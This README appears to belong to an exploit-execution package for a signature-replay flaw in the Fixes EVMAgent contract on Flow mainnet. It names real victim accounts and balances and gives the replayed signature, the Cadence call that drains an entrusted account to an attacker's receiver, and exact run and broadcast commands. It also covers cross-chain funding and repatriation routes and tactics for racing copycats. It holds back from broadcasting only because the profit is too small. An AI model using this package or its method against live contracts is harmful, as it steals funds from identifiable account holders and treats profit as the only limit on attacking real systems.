# EX-102 — Fixes frc20 / EVMAgent signature replay — Flow Cadence broadcast package

**Status: NO-GO (profit < $5). Default mode is `--dry-run` read-only preflight.**
The author did not sign or broadcast anything. Never put a private key in a file,
URL or shell history; this package reads `FLOW_PRIVATE_KEY` from the environment and
only materialises it into a mode-0600 temporary `flow.json`/key file under `mktemp -d`,
deleted by `trap` on exit.

## Target / chain

- Chain: **Flow Cadence mainnet** (non-EVM; Flow EVM chain id 747 is separate and only used for bridge route)
- Protocol account: `0xd2abb5dbf5e08666` (Fixes World; 38 verified contracts, 102 child accounts)
- Relevant contracts: `EVMAgent` `0xd2abb5dbf5e08666` (hash `cb735101…b9b9e6`), `ETHUtils` `0xd2abb5dbf5e08666` (hash `58018c86…3f50dcc64`), `FRC20AccountsPool` `0xd2abb5dbf5e08666`
- PoC victim entrusted account: `0xb863a5c15d583baa` (40.00000000 FLOW)
- Agency resource: `0xe06b3e160d04ca42`
- Attacker EVM address derived from public key: `0xee488214a27c7eeb952833f443b1b2ce0e16f3c4`
- Creation signature/timestamp: `9e6be579…83d5` / `0b2b5a2d…c7a435` / `1723462999885` (permanently public; message `op=create-entrusted-account-by-social(String|String),params=Fixes|72b3407c-9bef-4246-84d6-876bcf3062fc,address=0xee488214a27c7eeb952833f443b1b2ce0e16f3c4,timestamp=1723462999885`)
- Explorer: https://flowscan.io/account/0xd2abb5dbf5e08666 and https://flowscan.io/account/0xb863a5c15d583baa

## What the package does

`tx/replay_entrusted.cdc` calls `EVMAgent.borrowAgency(0xe06b3e160d04ca42)` then
`agency.verifyAndBorrowEntrustedAccount("create-entrusted-account-by-social(String|String)", ["Fixes","72b3407c-9bef-4246-84d6-876bcf3062fc"], hexPublicKey, hexSignature, timestamp)`.
The creation signature verifies (no nonce/expiry/action binding), charges **0.01 FLOW** from the entrusted account to the agency, returns the full unrestricted auth account, borrows its FlowToken vault and deposits the entire balance to `receiverAddr` (should be your own Flow account). Expected PoC result: victim 40.00000000 -> 0, attacker receiver +39.99000000 FLOW (minus negligible payer tx fee).

Only accounts with >0.01 FLOW are profitable: `0xb863a5c15d583baa` (40), `0xf516e21d1a6a2d7c` (9), `0xcd581a3b7062db97` (0.99 + 4000 fixes), `0x35aa33f3e8ae9c33` (0.32500056), `0xc89b47af254e5a94` (0.1352 + 4000 fixes). The other 32 entrusted accounts hold exactly 0.01 FLOW which is consumed by the 0.01 fee (net 0). Total max attacker-net FLOW 50.40020056 = **$0.6520** at live FLOW $0.0129356796 (+ fixes FRC20 benchmark $0.0211, no firm bid) = **$0.6731 << $5**.

## Files

- `run.sh` — guarded runner: default `--dry-run` runs read-only Flow CLI preflight script; `--build` builds unsigned tx only; `--broadcast` requires `CONFIRM_BROADCAST=YES`, `FLOW_ADDRESS`, `FLOW_PRIVATE_KEY`, `FLOW_RECEIVER`, writes a mode-0600 temporary flow.json/key file, then calls `flow transactions send`; removes temp files on exit; never prints keys.
- `submit.sh` — wrapper to `run.sh`.
- `flow.json` — mainnet network config, no accounts/keys.
- `tx/replay_entrusted.cdc` — Cadence transaction (no key, takes args).
- `scripts/preflight.cdc` — read-only Cadence script verifying live ETHUtils signature, account key/pool mapping, agency management and victim balance.
- `unsigned_tx.json` — transaction arguments/template with placeholders; no key/signature.

## Environment variables (names only)

| Variable | Required | Meaning |
|---|---|---|
| `FLOW_CLI` | optional | Flow CLI binary (v2.19+; defaults to `flow`) |
| `FLOW_ADDRESS` | build/broadcast | Your funded Flow Cadence account address (payer/proposer/authorizer) |
| `FLOW_PRIVATE_KEY` | build/broadcast | Your Flow account private key (0x-prefixed hex, read from env only; ECDSA_P256/SHA3_256) |
| `FLOW_RECEIVER` | build/broadcast | Your Flow receiver address (must have `/public/flowTokenReceiver`) |
| `CONFIRM_BROADCAST` | only `--broadcast` | Must equal `YES` |
| `AGENCY_ADDR`, `ENTRUSTED_ADDR`, `PLATFORM`, `PLATFORM_ID`, `PUBKEY`, `SIG`, `TIMESTAMP` | optional | Override PoC defaults; env only |

## Exact commands

```sh
cd execution-campaign/reports/EX-102-fixes-frc20-evmagent-signature-replay/broadcast
export FLOW_CLI=<path_to_flow_cli>      # env only; e.g. /tmp/flowcli/flow-cli in audit environment
./run.sh --dry-run                      # read-only preflight; no key needed
# Preflight expected output (live):
# signatureValid=true, accountKey=Fixes:72b3407c-9bef-4246-84d6-876bcf3062fc,
# poolMappedToVictim=true, agencyManagedSocial=true,
# entrustedBalanceFLOW=40.00000000, expectedAttackerReceivableFLOW=39.99000000
export FLOW_ADDRESS=<YOUR_FLOW_ADDRESS>
export FLOW_PRIVATE_KEY=<YOUR_FLOW_PRIVATE_KEY>
export FLOW_RECEIVER=<YOUR_RECEIVER_FLOW_ADDRESS>
./run.sh --build                         # optional: unsigned tx build only (no broadcast)
export CONFIRM_BROADCAST=YES
./run.sh --broadcast                     # ONLY real broadcast command (NO-GO; intentionally gated)
```

## Abort conditions

- `--broadcast` without `CONFIRM_BROADCAST=YES`.
- Missing `FLOW_ADDRESS`/`FLOW_PRIVATE_KEY` (and `FLOW_RECEIVER` for broadcast).
- Preflight failure: `signatureValid=false`, `poolMappedToVictim=false`, `agencyManagedSocial=false`, or `entrustedBalanceFLOW` is 0; wrong network; Flow CLI script/send error; receiver capability missing.
- Never reuse a key in logs; `run.sh` `umask 077` + `mktemp -d` + `trap cleanup`.

## Cross-chain funding and repatriation (ETH treasury)

- **ETH → Flow (gas + account funding):** Relay live quote chain 1→747 (Flow EVM) `0.01 ETH ($15.3776) -> 1,175.936433885018974317 FLOW ($15.2027)`, total impact `-1.14%`, min output `1,152.417705207318594830 FLOW`, ~1 s, deposit contract `0x4cd00e387622c35bddb9b4c962c136462338bc31`. Then Flow Cross-VM Bridge native FLOW EVM→Cadence: Cadence bridge `0x1e4aa0b87d10b141`, EVM bridge factory `0x1c6dea788ee774cf15bcd3d7a07ede892ef0be40`, escrow COA `0x00000000000000000000000249250a5c27ecab3b` (use `EVMAddress` deposit/withdraw via Cadence tx). Fallback: CEX (Binance/Coinbase/Kraken) FLOW withdrawal (min/fee UNVERIFIED), Flow Bridge (bridge.flow.com), Stargate USDC/USDT/ETH routes.
- **Flow → ETH (repatriate FLOW):** Cadence FLOW → Flow EVM via Cross-VM Bridge, then **Relay Flow EVM (747) → Ethereum (1)** (route supported; exact 50-FLOW quote rate-limited without API key in audit -> UNVERIFIED live output/min/fee; 0.01 ETH direction showed ~1.14% impact). Fallbacks: Flow Bridge/Superbridge, CEX FLOW deposit (min/fee UNVERIFIED), Stargate.
- **Net:** funding minimum sample $15.38 already exceeds entire extractable value $0.673; net to ETH treasury is ≤$0 / uneconomic. On-Flow FLOW value $0.652 if using an existing Flow account; fixes token realizable value $0 (no firm bid).

## Private mempool / ordering

Flow Cadence has **no** Flashbots/private mempool; exploit is one atomic Flow transaction (signature verify + 0.01 fee + withdraw + deposit). Submit directly to a Flow access node or own node (`flow transactions send` with mainnet config). Copycats can see the public creation signature and race the same 40 FLOW account; use preflight immediately followed by direct submission; no secret/signature protection exists. Value is tiny ($0.52) so copycat incentive low; worst-case loss if copycat wins after funding an account is the funding/tx cost (up to ~$15.38 if using Relay 0.01 ETH quote), not principal.

## Rollback / exit plan

Flow transaction is atomic: any revert (fee withdrawal, vault borrow, receiver deposit) rolls back all state, only payer tx fee (~tiny FLOW) is lost. If tx succeeds, victim balance is 0 and receiver has 39.99 FLOW; bridge/CEX out is uneconomic at $0.52, so hold or accumulate (NO-GO). If temp key file ever created, `trap` removes the temp directory on exit/interrupt; never commit keys.
